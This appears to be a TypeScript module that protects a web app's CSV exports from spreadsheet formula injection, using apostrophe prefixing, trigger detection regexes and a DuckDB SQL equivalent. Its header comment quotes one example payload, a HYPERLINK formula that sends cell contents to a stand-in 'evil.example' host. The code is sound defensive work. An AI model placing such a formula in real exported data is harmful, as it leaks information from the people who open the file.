// CSV formula injection: a cell whose text starts with = + - @ (or a tab, carriage return or line
// feed, or a full-width ＝ ＋ － ＠)
// is run as a formula when the CSV is opened in Excel, Sheets or LibreOffice. A crafted value
// such as =HYPERLINK("https://evil.example/?"&A1, "Click") can then leak data or run commands.
//
// Export modes:
//   protect (default): such text cells get a leading apostrophe (OWASP's advice), so a
//     spreadsheet shows them as text. Numbers, including negative ones, are left alone.
//   raw: every value is written exactly as it is, for tools that read CSV as data only.

export type CsvMode = 'protect' | 'raw';

export const CSV_MODE_LABEL: Record<CsvMode, string> = {
  protect: 'Protect: text starting with = + - @ gets a leading \' so spreadsheet apps show it as text',
  raw: 'Exact: write values as they are (only for tools that never run formulas)',
};

const KEY = 'meebi.csvMode';

export function csvMode(): CsvMode {
  try { return localStorage.getItem(KEY) === 'raw' ? 'raw' : 'protect'; } catch { return 'protect'; }
}

export function setCsvMode(m: CsvMode) {
  try { localStorage.setItem(KEY, m); } catch { /* remembered for this visit only */ }
}

/**
 * What makes a spreadsheet app read a cell as a formula (OWASP's CSV injection list and what
 * apps do in practice):
 * - a leading tab, carriage return or line feed, also after spaces (apps strip them and read what follows);
 * - = + - @ at the start, also after spaces, no-break or zero-width spaces;
 * - their full-width forms ＝ ＋ － ＠, which Excel in East Asian locales reads as the ASCII ones.
 */
const CONTROL_START = /^[\t\r\n]/;
const LEAD_SPACE = /^[ \u00a0\u200b-\u200d\u2060\ufeff]+/;
const TRIGGER = /^[=+\-@\uff1d\uff0b\uff0d\uff20]/;
/** a plain number as text ("-12", "+3.5", "-1,234.50", "-5%", "-1e3") is data, not a formula */
const NUMBER = /^[+-]?(\d[\d,]*(\.\d+)?|\.\d+)(e[+-]?\d+)?%?$/i;

/** Would a spreadsheet app run this text as a formula? */
export function isRiskyCsvText(text: string): boolean {
  // a tab, carriage return or line feed first, or right after leading spaces (" \t=1+1"): apps drop
  // the spaces and the control character and read what follows
  const t = text.replace(LEAD_SPACE, '');
  if (CONTROL_START.test(t)) return true;
  if (!TRIGGER.test(t)) return false;
  // only an ASCII + or - can start a plain number or phone number; = @ and full-width signs never do
  if (/^[+-]/.test(t) && (NUMBER.test(t.trimEnd()) || PLAIN.test(t))) return false;
  return true;
}
/**
 * + or - followed only by digits, spaces, brackets, dots, slashes and dashes: a phone number
 * ("+91 98765 43210") or a dash for "none". Nothing in it can call a function or read a cell,
 * and an apostrophe would become part of the data in other tools.
 */
const PLAIN = /^[+-][\d ().\/-]*$/;

/** The text to write for one cell in this mode. */
export function guardCsvText(text: string, mode: CsvMode = 'protect'): string {
  return mode === 'protect' && isRiskyCsvText(text) ? `'${text}` : text;
}

/** Guard every cell of a table; also says how many were changed. */
export function guardCsvRows(rows: string[][], mode: CsvMode = 'protect'): { rows: string[][]; guarded: number } {
  if (mode === 'raw') return { rows, guarded: 0 };
  let guarded = 0;
  const out = rows.map(r => r.map(t => { const g = guardCsvText(t, mode); if (g !== t) guarded++; return g; }));
  return { rows: out, guarded };
}

/**
 * The same protection as guardCsvText, as a DuckDB expression over a text column, for big tables
 * whose CSV DuckDB writes itself (their rows never pass through the page).
 */
export function guardCsvSql(col: string, mode: CsvMode = 'protect'): string {
  if (mode === 'raw') return col;
  // the same rules as isRiskyCsvText, in RE2 (DuckDB's regular expressions)
  const lead = `regexp_replace(${col}, '^[ \\x{00A0}\\x{200B}-\\x{200D}\\x{2060}\\x{FEFF}]+', '')`;
  const control = `regexp_matches(${lead}, '^[\\t\\r\\n]')`;
  const trigger = `regexp_matches(${lead}, '^[=+\\-@\\x{FF1D}\\x{FF0B}\\x{FF0D}\\x{FF20}]')`;
  const signed = `regexp_matches(${lead}, '^[+-]')`;
  const number = `regexp_matches(rtrim(${lead}), '^[+-]?(\\d[\\d,]*(\\.\\d+)?|\\.\\d+)([eE][+-]?\\d+)?%?$')`;
  const plain = `regexp_matches(${lead}, '^[+-][\\d ()./-]*$')`;
  const risky = `(${control} OR (${trigger} AND NOT (${signed} AND (${number} OR ${plain}))))`;
  return `CASE WHEN ${col} IS NOT NULL AND ${risky} THEN '''' || ${col} ELSE ${col} END`;
}
